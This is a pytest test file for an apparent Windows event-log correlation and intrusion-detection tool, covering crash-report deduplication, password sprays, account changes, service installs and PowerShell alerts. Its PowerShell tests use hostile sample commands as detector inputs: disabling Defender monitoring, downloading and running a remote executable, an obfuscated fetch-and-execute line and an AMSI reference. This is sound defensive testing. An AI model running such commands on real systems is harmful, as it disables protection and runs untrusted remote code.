"""What a responder has to be able to rely on: no attack hidden, no error counted a hundred times."""

import pytest
from test_intrusion_rules import (
    DEFENDER,
    POWERSHELL,
    SECURITY,
    SUCCESS_RULE,
    failures,
    of,
    record,
    signed_in,
)

from app.correlate import correlate, correlate_with_campaigns

SPRAY_RULE = "windows.auth.password-spray"
FAILED_RULE = "windows.auth.failed-logon"
SCRIPT_RULE = "windows.powershell.suspicious-script"
WER = ("Windows Error Reporting", "Application")
SYSTEM_WER = ("Microsoft-Windows-WER-SystemErrorReporting", "System")
SCM = ("Service Control Manager", "System")
DAY = 86_400


def spray(names, *, start=0.0, step=10.0, first=1, address="192.0.2.9"):
    return [
        failures(1, account=name, address=address, start=start + index * step, first=first + index)[0]
        for index, name in enumerate(names)
    ]


# --- repeated reports ---------------------------------------------------------


def report(number, seconds, kind, code, report_id):
    return record(number, seconds, WER, 1001, 4, EventName=kind, P1=code, ReportId=report_id)


@pytest.mark.parametrize(
    ("kind", "rule"), [("BlueScreen", "windows.system.bugcheck"), ("LiveKernelEvent", "windows.system.live-kernel")]
)
def test_one_error_that_windows_reports_for_days_is_one_incident(kind, rule):
    events = [report(n + 1, n * DAY / 10, kind, "9f", "guid-1") for n in range(100)]
    [incident] = of(rule, events)
    assert incident.evidence_event_ids == ["1"]
    assert "99 more times" in " ".join(incident.reasons)


def test_another_report_is_another_error():
    events = [report(1, 0, "BlueScreen", "9f", "guid-1"), report(2, DAY, "BlueScreen", "9f", "guid-2")]
    assert len(of("windows.system.bugcheck", events)) == 2


def test_reports_without_an_id_are_never_taken_for_repeats():
    events = [report(1, 0, "BlueScreen", "9f", ""), report(2, DAY, "BlueScreen", "9f", "")]
    assert len(of("windows.system.bugcheck", events)) == 2


def test_the_system_and_the_application_log_report_the_same_blue_screen():
    system = record(1, 0, SYSTEM_WER, 1001, 2, param1="0x0000009f (0x3, 0x0)", param2="C:\\x.dmp", param3="guid-1")
    assert len(of("windows.system.bugcheck", [system, report(2, DAY, "BlueScreen", "9f", "guid-1")])) == 1


# --- noise --------------------------------------------------------------------


def test_a_message_that_keeps_coming_back_is_one_campaign():
    events = [record(n + 1, n * 3_600, ("Contoso-Driver", "System"), 11, 3) for n in range(50)]
    incidents, campaigns = correlate_with_campaigns(events)
    assert len(incidents) == 50
    [campaign] = campaigns
    assert len(campaign.incident_ids) == 50
    assert "50 separate windows" in campaign.reasons[0]


def test_failed_sign_ins_far_apart_stay_separate():
    events = [failures(1, start=n * DAY, first=n + 1)[0] for n in range(10)]
    assert correlate_with_campaigns(events)[1] == []


def test_the_dcom_message_that_microsoft_calls_harmless_is_informational():
    [incident] = correlate([record(1, 0, ("Microsoft-Windows-DistributedCOM", "System"), 10016, 3, param4="{x}")])
    assert incident.severity == "info"
    assert "Microsoft" in incident.reasons[0]


def test_a_probable_break_in_outranks_a_crash_and_an_unknown_error():
    crash = record(90, 0, ("Application Error", "Application"), 1000, 2, AppName="notepad.exe")
    unknown = record(91, 0, ("Contoso", "System"), 5, 2)
    severity = {i.rule_id: i.severity for i in correlate([crash, unknown, *failures(20, step=1), signed_in(50, 40)])}
    assert severity[SUCCESS_RULE] == "critical"
    assert severity[FAILED_RULE] == "error"
    assert severity["windows.crash.application-report"] == "warning"
    assert severity["windows.generic.attention"] == "warning"


def test_one_typing_error_is_informational():
    [incident] = correlate(failures(1))
    assert incident.severity == "info"


# --- sign-ins -----------------------------------------------------------------


def test_an_earlier_failure_does_not_hide_a_spray():
    events = [*spray(["alice"]), *spray(["bob", "carol", "dave"], start=290, step=15, first=2)]
    [incident] = of(SPRAY_RULE, events)
    assert {"2", "3", "4"} <= set(incident.evidence_event_ids)
    assert (incident.end - incident.start).total_seconds() <= 300


def test_a_long_spray_is_reported_in_bounded_windows():
    incidents = of(SPRAY_RULE, spray([f"user{n}" for n in range(60)], step=30))
    assert sum(incident.original_count for incident in incidents) >= 58
    assert all((i.end - i.start).total_seconds() <= 300 for i in incidents)


def test_a_family_at_one_pc_is_not_a_spray():
    assert of(SPRAY_RULE, spray(["alice", "bob", "carol"], address="127.0.0.1")) == []


@pytest.mark.parametrize(("name", "extra"), [("ANONYMOUS LOGON", {}), ("LAB-SRV$", {}), ("svc", {"LogonType": "5"})])
def test_a_sign_in_without_a_password_does_not_take_the_blame(name, extra):
    events = [
        *spray([f"u{n}" for n in range(6)], step=1),
        signed_in(10, 7, account=name, **extra),
        *spray([f"w{n}" for n in range(4)], start=8, step=1, first=11),
        signed_in(20, 20, account="victim"),
    ]
    [incident] = of(SUCCESS_RULE, events)
    assert incident.title.endswith(": victim")


def test_signing_in_with_an_own_account_does_not_clear_the_traces():
    events, number = [], 1
    for turn in range(5):
        for step in range(4):
            events += spray([f"u{turn}{step}"], start=turn * 20 + step, first=number)
            number += 1
        events.append(signed_in(number, turn * 20 + 5, account="attacker"))
        number += 1
    events.append(signed_in(number, 110, account="victim"))
    assert {incident.title.rsplit(": ")[-1] for incident in of(SUCCESS_RULE, events)} == {"attacker", "victim"}


def test_the_owner_at_the_console_is_not_the_attacker_on_the_network():
    events = [*failures(6), signed_in(9, 90, address="127.0.0.1", LogonType="2")]
    assert of(SUCCESS_RULE, events) == []


def test_an_account_is_followed_across_its_notations():
    events = [
        *failures(8, account="admin@corp.example", address="-"),
        signed_in(9, 90, account="admin", address="-", TargetDomainName="CORP"),
    ]
    [incident] = of(SUCCESS_RULE, events)
    assert incident.original_count == 9


def test_a_domain_controller_reports_a_spray():
    kerberos = [
        record(n, n, SECURITY, 4771, TargetUserName=f"u{n}", IpAddress="::ffff:192.0.2.9", Status="0x18")
        for n in range(1, 21)
    ]
    ntlm = [
        record(n, n, SECURITY, 4776, TargetUserName=f"u{n}", Workstation="KALI", Status="0xc000006a")
        for n in range(31, 51)
    ]
    for events in (kerberos, ntlm):
        assert events[0].summary.startswith("Failed sign-in for u")
        [incident] = of(SPRAY_RULE, events)
        assert incident.severity == "error"
        assert "20 distinct accounts" in incident.reasons[0]


def test_a_successful_check_on_a_domain_controller_ends_the_guessing():
    guesses = [
        record(n, n, SECURITY, 4771, TargetUserName="alice", IpAddress="::ffff:192.0.2.9", Status="0x18")
        for n in range(1, 9)
    ]
    ticket = record(20, 20, SECURITY, 4768, TargetUserName="alice", IpAddress="::ffff:192.0.2.9", Status="0x0")
    [incident] = of(SUCCESS_RULE, [*guesses, ticket])
    assert incident.severity == "critical"


def test_ordinary_domain_traffic_is_not_a_failure():
    quiet = [
        record(1, 0, SECURITY, 4776, TargetUserName="alice", Workstation="PC", Status="0x0"),
        record(2, 1, SECURITY, 4768, TargetUserName="alice", Status="0x0"),
        record(3, 2, SECURITY, 4771, TargetUserName="alice", Status="0x25"),
        record(4, 3, SECURITY, 4776, TargetUserName="alice", Workstation="PC", Status="0xc0000224"),
    ]
    assert correlate(quiet) == []


def test_one_attempt_that_is_logged_twice_counts_once():
    events = []
    for n in range(3):
        ntlm = {"TargetUserName": "alice", "Workstation": "PC", "Status": "0xc000006a"}
        events.append(record(n * 2 + 1, n * 5, SECURITY, 4776, **ntlm))
        events.append(record(n * 2 + 2, n * 5 + 0.1, SECURITY, 4625, TargetUserName="alice", IpAddress="192.0.2.9"))
    [incident] = of(FAILED_RULE, events)
    assert incident.original_count == 3
    assert of(SUCCESS_RULE, [*events, signed_in(9, 30)]) == []


# --- persistence and protection -----------------------------------------------


def test_a_service_in_the_security_log_is_reported_once_with_its_system_record():
    audit = record(1, 0, SECURITY, 4697, ServiceName="PSEXESVC", ServiceFileName="%SystemRoot%\\PSEXESVC.exe")
    system = record(2, 1, SCM, 7045, 4, ServiceName="PSEXESVC")
    [incident] = of("windows.service.installed", [audit, system])
    assert incident.original_count == 2
    assert audit.summary == "Service installed: PSEXESVC"


def test_a_changed_audit_policy_is_reported():
    [incident] = of("windows.audit.policy-changed", [record(1, 0, SECURITY, 4719, SubjectUserName="eve")])
    assert incident.severity == "warning"
    [machine] = of("windows.audit.policy-changed", [record(1, 0, SECURITY, 4719, SubjectUserName="LAB-PC$")])
    assert machine.severity == "info"


def test_a_new_defender_exclusion_is_reported_and_other_settings_are_not():
    added = {"New Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\ = 0x0"}
    [incident] = of("windows.defender.exclusion", [record(1, 0, DEFENDER, 5007, 4, **added)])
    assert incident.severity == "warning"
    other = {"New Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Signature Updates\\X = 0x1"}
    assert correlate([record(1, 0, DEFENDER, 5007, 4, **other)]) == []
    removed = {"Old Value": added["New Value"], "New Value": ""}
    assert correlate([record(1, 0, DEFENDER, 5007, 4, **removed)]) == []


ALICE, BOB = "S-1-5-21-1-2-3-1001", "S-1-5-21-1-2-3-1002"


def created(number, sid, name):
    return record(number, number, SECURITY, 4720, TargetUserName=name, TargetSid=sid)


def added(number, sid, group_sid, name="Group", event_id=4732):
    return record(number, number, SECURITY, event_id, MemberSid=sid, TargetSid=group_sid, TargetUserName=name)


def test_created_and_added_needs_the_same_account():
    [incident] = of("windows.account.change", [created(1, ALICE, "alice"), added(2, BOB, "S-1-5-32-555")])
    assert incident.title == "User account created; security group membership changed"
    [incident] = of("windows.account.change", [created(1, ALICE, "alice"), added(2, ALICE, "S-1-5-32-555")])
    assert incident.title == "Account created and added to a security group"


def test_the_group_every_new_account_gets_says_nothing():
    default = added(2, ALICE, "S-1-5-21-1-2-3-513", "None", 4728)
    [incident] = of("windows.account.change", [created(1, ALICE, "alice"), default])
    assert incident.title == "User account created"
    assert incident.severity == "warning"


@pytest.mark.parametrize("group", ["S-1-5-32-544", "S-1-5-21-1-2-3-512", "S-1-5-21-1-2-3-519"])
def test_a_new_administrator_is_serious(group):
    [incident] = of("windows.account.change", [added(2, ALICE, group)])
    assert incident.title == "Account added to an administrators group"
    assert incident.severity == "error"


# --- PowerShell ---------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "Set-MpPreference `\n  -DisableRealtimeMonitoring $true",
        "(New-Object Net.WebClient).DownloadFile('http://192.0.2.1/a.exe','a.exe'); Start-Process a.exe",
        "I`E`X (I`wr http://192.0.2.1/a.ps1)",
    ],
)
def test_simple_detours_are_recognised(text):
    [incident] = of(SCRIPT_RULE, [record(1, 0, POWERSHELL, 4104, 5, ScriptBlockText=text)])
    assert incident.severity == "error"


def test_powershell_7_is_checked_too():
    source = ("PowerShellCore", "PowerShellCore/Operational")
    assert of(SCRIPT_RULE, [record(1, 0, source, 4104, 5, ScriptBlockText="[x]::AmsiUtils")])


def test_a_script_that_only_powershell_marked_stays_a_warning():
    [incident] = of(SCRIPT_RULE, [record(1, 0, POWERSHELL, 4104, 3, ScriptBlockText="Get-Something")])
    assert incident.severity == "warning"
